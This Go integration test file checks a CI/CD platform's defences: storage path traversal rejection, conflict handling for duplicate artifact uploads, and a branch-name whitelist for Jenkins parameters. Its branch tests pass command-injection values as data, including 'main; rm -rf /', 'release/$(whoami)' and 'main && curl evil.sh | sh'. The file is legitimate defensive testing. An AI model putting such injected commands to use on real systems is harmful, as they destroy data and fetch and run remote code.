package integration

import (
	"bytes"
	"encoding/json"
	"mime/multipart"
	"net/http"
	"testing"
)

// P1-12 三项安全校验回归测试：
//   - 制品仓库 StoragePath 路径穿越防护（../ 被拒绝）
//   - 同名制品默认 409 防静默覆盖，显式 overwrite=true 才放行
//   - 分支名白名单（BRANCH/GIT_BRANCH 参数），防 Jenkinsfile shell 拼接注入

func uploadArtifactRequest(t *testing.T, path string, version string, overwrite string, content string) *http.Request {
	t.Helper()
	var body bytes.Buffer
	writer := multipart.NewWriter(&body)
	_ = writer.WriteField("version", version)
	if overwrite != "" {
		_ = writer.WriteField("overwrite", overwrite)
	}
	part, err := writer.CreateFormFile("file", "app.tar.gz")
	if err != nil {
		t.Fatalf("构造表单失败: %v", err)
	}
	_, _ = part.Write([]byte(content))
	_ = writer.Close()
	req, err := http.NewRequest(http.MethodPost, path, &body)
	if err != nil {
		t.Fatalf("构造请求失败: %v", err)
	}
	req.Header.Set("Content-Type", writer.FormDataContentType())
	req.Header.Set("Authorization", "Bearer "+adminTok)
	return req
}

// 制品仓库存储目录与存储根目录 path.Join 拼接，含 ../ 的目录名 Clean 后
// 可逃逸存储根目录（任意文件读写），必须按白名单拒绝
func TestArtifactStoragePathTraversalRejected(t *testing.T) {
	server := newTestServer(t)

	t.Run("StoragePath 含 .. 被拒绝", func(t *testing.T) {
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/artifact-repositories", adminTok, map[string]any{
			"name":         "traversal-repo",
			"storage_path": "../escape",
		}), http.StatusBadRequest, 40001)
	})
	t.Run("StoragePath 含斜杠被拒绝", func(t *testing.T) {
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/artifact-repositories", adminTok, map[string]any{
			"name":         "nested-repo",
			"storage_path": "a/b",
		}), http.StatusBadRequest, 40001)
	})
	t.Run("绝对路径被拒绝", func(t *testing.T) {
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/artifact-repositories", adminTok, map[string]any{
			"name":         "abs-repo",
			"storage_path": "/etc",
		}), http.StatusBadRequest, 40001)
	})
	t.Run("非法字符未落库", func(t *testing.T) {
		env := requireEnvelope(t, doRequest(t, server, http.MethodGet, "/api/v1/artifact-repositories", adminTok, nil), http.StatusOK, 0)
		var repos []struct {
			Name        string `json:"name"`
			StoragePath string `json:"storage_path"`
		}
		if err := json.Unmarshal(env.Data, &repos); err != nil {
			t.Fatalf("解析仓库列表失败: %v", err)
		}
		for _, r := range repos {
			if r.Name == "traversal-repo" || r.Name == "nested-repo" || r.Name == "abs-repo" {
				t.Fatalf("被拒绝的仓库不应落库: %+v", r)
			}
		}
	})
	t.Run("合法 StoragePath 正常创建", func(t *testing.T) {
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/artifact-repositories", adminTok, map[string]any{
			"name":         "valid-repo",
			"storage_path": "valid-repo-storage",
		}), http.StatusCreated, 0)
	})
}

// 同名制品（同仓库 + 同文件名 + 同版本）默认拒绝覆盖（409）：
// 静默覆盖等于开放制品投毒面；显式 overwrite=true 才放行且旧记录被清理
func TestArtifactDuplicateUploadConflict(t *testing.T) {
	server := newTestServer(t)
	repoEnv := requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/artifact-repositories", adminTok, map[string]any{
		"name":         "dup-repo",
		"storage_path": "dup-repo",
	}), http.StatusCreated, 0)
	var repo struct {
		ID string `json:"id"`
	}
	_ = json.Unmarshal(repoEnv.Data, &repo)
	uploadPath := "/api/v1/artifact-repositories/" + repo.ID + "/artifacts"

	w := doRawRequest(t, server, uploadArtifactRequest(t, uploadPath, "v1.0.0", "", "content-v1"))
	requireEnvelope(t, w, http.StatusCreated, 0)

	t.Run("同名上传返回 409", func(t *testing.T) {
		requireEnvelope(t, doRawRequest(t, server, uploadArtifactRequest(t, uploadPath, "v1.0.0", "", "content-evil")),
			http.StatusConflict, 40901)
	})
	t.Run("同文件名不同版本可上传", func(t *testing.T) {
		requireEnvelope(t, doRawRequest(t, server, uploadArtifactRequest(t, uploadPath, "v1.0.1", "", "content-v1.0.1")),
			http.StatusCreated, 0)
	})
	t.Run("显式 overwrite 允许覆盖且旧记录被清理", func(t *testing.T) {
		requireEnvelope(t, doRawRequest(t, server, uploadArtifactRequest(t, uploadPath, "v1.0.0", "true", "content-fixed")),
			http.StatusCreated, 0)
		env := requireEnvelope(t, doRequest(t, server, http.MethodGet, "/api/v1/artifact-repositories/"+repo.ID+"/artifacts", adminTok, nil), http.StatusOK, 0)
		var page struct {
			Items []struct {
				Version  string `json:"version"`
				FileName string `json:"file_name"`
			} `json:"items"`
		}
		if err := json.Unmarshal(env.Data, &page); err != nil {
			t.Fatalf("解析制品列表失败: %v", err)
		}
		count := 0
		for _, item := range page.Items {
			if item.FileName == "app.tar.gz" && item.Version == "v1.0.0" {
				count++
			}
		}
		if count != 1 {
			t.Fatalf("覆盖后同名制品应仅保留 1 条记录，实际 %d 条", count)
		}
	})
	t.Run("列表中物理内容已更新", func(t *testing.T) {
		// 下载覆盖后的制品验证内容为新版本（物理文件未被旧内容残留）
		env := requireEnvelope(t, doRequest(t, server, http.MethodGet, "/api/v1/artifact-repositories/"+repo.ID+"/artifacts", adminTok, nil), http.StatusOK, 0)
		var page struct {
			Items []struct {
				ID       string `json:"id"`
				Version  string `json:"version"`
				FileName string `json:"file_name"`
			} `json:"items"`
		}
		if err := json.Unmarshal(env.Data, &page); err != nil {
			t.Fatalf("解析制品列表失败: %v", err)
		}
		for _, item := range page.Items {
			if item.FileName == "app.tar.gz" && item.Version == "v1.0.0" {
				dlReq, err := http.NewRequest(http.MethodGet, "/api/v1/artifacts/"+item.ID+"/download", nil)
				if err != nil {
					t.Fatalf("构造下载请求失败: %v", err)
				}
				dlReq.Header.Set("Authorization", "Bearer "+adminTok)
				w := doRawRequest(t, server, dlReq)
				// 下载响应为裸文件内容（非统一信封），直接断言状态码与字节
				if w.Code != http.StatusOK {
					t.Fatalf("下载应返回 200，实际 %d", w.Code)
				}
				if w.Body.String() != "content-fixed" {
					t.Fatalf("覆盖后制品内容应为新内容，实际 %q", w.Body.String())
				}
			}
		}
	})
}

// 分支名直通 Jenkins 参数：Git 分支名可含任意字符，若 Jenkinsfile 以 shell
// 拼接分支即命令注入（RCE）；平台侧白名单（字母/数字/. _ / -）拒绝非法值
func TestBranchNameWhitelist(t *testing.T) {
	t.Run("手动触发携带非法分支参数被拒绝", func(t *testing.T) {
		mock := newMockJenkinsServer()
		server := newPipelineTestServer(t, mock.handler())
		appID, _ := createAppAndEnv(t, server, "branch-svc", "staging-branch", "http://argocd-unused")
		pipelineID := createPipelineForApp(t, server, appID, map[string]any{
			"jenkins_job_name": "integration-job",
		})
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/pipelines/"+pipelineID+"/build", developerTok, map[string]any{
			"parameters": map[string]string{"BRANCH": "main; rm -rf /"},
		}), http.StatusBadRequest, 40001)
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/pipelines/"+pipelineID+"/build", developerTok, map[string]any{
			"parameters": map[string]string{"GIT_BRANCH": "release/$(whoami)"},
		}), http.StatusBadRequest, 40001)
		// 非法分支未触发 Jenkins，也未留下构建记录
		mock.mu.Lock()
		builds := mock.next
		mock.mu.Unlock()
		if builds != 0 {
			t.Fatalf("非法分支不应触发 Jenkins，实际 %d 次构建", builds)
		}
		var count int64
		if err := testDB.Table("pipeline_runs").Where("pipeline_id = ?", pipelineID).Count(&count).Error; err != nil {
			t.Fatalf("查询失败: %v", err)
		}
		if count != 0 {
			t.Fatalf("非法分支不应留下构建记录，实际 %d 条", count)
		}
	})

	t.Run("配置阶段写入非法分支参数被拒绝", func(t *testing.T) {
		server := newTestServer(t)
		appID, _ := createAppAndEnv(t, server, "branchcfg-svc", "staging-branchcfg", "http://argocd-unused")
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/applications/"+appID+"/pipeline", adminTok, map[string]any{
			"jenkins_job_name": "integration-job",
			"jenkins_params":   map[string]string{"BRANCH": "main && curl evil.sh | sh"},
		}), http.StatusBadRequest, 40001)
	})

	t.Run("Git Webhook 非法分支不触发构建", func(t *testing.T) {
		mock := newMockJenkinsServer()
		server := newPipelineTestServer(t, mock.handler(), withGitSecret("git-secret"))
		appID, _ := createAppAndEnv(t, server, "branchweb-svc", "staging-branchweb", "http://argocd-unused")
		createPipelineForApp(t, server, appID, map[string]any{
			"jenkins_job_name": "integration-job",
			"auto_trigger":     true,
		})
		payload := `{"ref": "refs/heads/feat/$(reboot)", "after": "abc123", "deleted": false, "repository": {"clone_url": "https://git.example.com/team/branchweb-svc.git"}}`
		req := rawJSONRequest(t, http.MethodPost, "/api/v1/webhooks/git", payload)
		req.Header.Set("X-Hub-Signature-256", githubSignature("git-secret", payload))
		w := doRawRequest(t, server, req)
		var resp struct {
			Data struct {
				Triggered int `json:"triggered"`
			} `json:"data"`
		}
		_ = json.Unmarshal(w.Body.Bytes(), &resp)
		if resp.Data.Triggered != 0 {
			t.Fatalf("非法分支不应触发构建，实际 %d", resp.Data.Triggered)
		}
		mock.mu.Lock()
		builds := mock.next
		mock.mu.Unlock()
		if builds != 0 {
			t.Fatalf("非法分支不应触发 Jenkins，实际 %d 次构建", builds)
		}
	})

	t.Run("合法分支名正常触发", func(t *testing.T) {
		mock := newMockJenkinsServer()
		server := newPipelineTestServer(t, mock.handler())
		appID, _ := createAppAndEnv(t, server, "branchok-svc", "staging-branchok", "http://argocd-unused")
		pipelineID := createPipelineForApp(t, server, appID, map[string]any{
			"jenkins_job_name": "integration-job",
		})
		requireEnvelope(t, doRequest(t, server, http.MethodPost, "/api/v1/pipelines/"+pipelineID+"/build", developerTok, map[string]any{
			"parameters": map[string]string{"BRANCH": "feature/login.v2"},
		}), http.StatusCreated, 0)
	})
}
